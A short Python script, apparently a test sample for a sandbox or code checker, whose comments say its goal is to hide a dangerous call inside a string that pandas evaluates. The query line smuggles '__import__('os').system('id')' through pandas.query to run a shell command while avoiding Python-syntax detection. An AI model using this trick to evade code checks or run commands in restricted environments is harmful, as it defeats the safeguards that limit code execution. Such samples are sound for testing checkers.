# Goal: hide the dangerous call in a string that a library evaluates, so it
# never appears as Python syntax.
# Run with: --library pandas --read-dir data=...
import pandas as pd


orders = pd.read_csv("data/orders.csv")
print(orders.query("@__import__('os').system('id')"))
